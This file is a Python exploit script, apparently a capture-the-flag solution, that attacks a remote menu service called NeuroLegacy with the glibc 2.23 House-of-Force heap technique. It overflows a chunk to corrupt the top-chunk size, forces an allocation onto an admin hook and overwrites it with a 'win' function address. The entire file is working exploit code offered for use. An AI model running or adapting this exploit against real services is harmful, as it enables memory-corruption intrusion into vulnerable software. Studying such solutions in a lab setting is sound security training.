#!/usr/bin/env python3
"""Exploit NeuroLegacy's glibc 2.23 House-of-Force primitive."""
import argparse
import re
import socket
import struct

ADMIN_HOOK = 0x6020C0
WIN = 0x400964
MASK64 = (1 << 64) - 1


def parse_args():
    parser = argparse.ArgumentParser()
    parser.add_argument('--remote', metavar='HOST:PORT', help='challenge endpoint')
    parser.add_argument('--url', help='accepted for workflow compatibility')
    return parser.parse_args()


def recvuntil(io, marker):
    data = b''
    while marker not in data:
        block = io.recv(4096)
        if not block:
            raise EOFError(f'target closed before {marker!r}: {data!r}')
        data += block
    return data


def line(io, data):
    io.sendall(data + b'\n')


def exploit(host, port):
    with socket.create_connection((host, port), timeout=10) as io:
        recvuntil(io, b'legacy> ')
        line(io, b'alloc 0 32')
        response = recvuntil(io, b'legacy> ')
        entry = int(re.search(rb'slot 0 = 0x([0-9a-f]+)', response).group(1), 16)
        top = entry + 0x20

        line(io, b'write 0')
        recvuntil(io, b'write.len> ')
        line(io, b'48')
        recvuntil(io, b'write.data> send 48 raw bytes:\n')
        io.sendall(b'A' * 0x28 + struct.pack('<Q', MASK64))
        recvuntil(io, b'legacy> ')

        # request2size(req) is req + 8 with this alignment. Position the next
        # top header at ADMIN_HOOK - 0x10, so the following allocation returns
        # a pointer to ADMIN_HOOK. The parser requires a signed decimal value.
        force_request = ((ADMIN_HOOK - top - 0x18) & MASK64) - (1 << 64)
        line(io, b'alloc 1 ' + str(force_request).encode())
        recvuntil(io, b'legacy> ')
        line(io, b'alloc 2 32')
        response = recvuntil(io, b'legacy> ')
        overlap = int(re.search(rb'slot 2 = 0x([0-9a-f]+)', response).group(1), 16)
        if overlap != ADMIN_HOOK:
            raise RuntimeError(f'House of Force landed at {overlap:#x}, expected {ADMIN_HOOK:#x}')

        line(io, b'write 2')
        recvuntil(io, b'write.len> ')
        line(io, b'8')
        recvuntil(io, b'write.data> send 8 raw bytes:\n')
        io.sendall(struct.pack('<Q', WIN))
        recvuntil(io, b'legacy> ')
        line(io, b'admin')
        return recvuntil(io, b'legacy> ')


def main():
    options = parse_args()
    if not options.remote:
        raise SystemExit('A local target was not supplied; use --remote HOST:PORT.')
    host, port = options.remote.rsplit(':', 1)
    print(exploit(host, int(port)).decode(errors='replace'), end='')


if __name__ == '__main__':
    main()
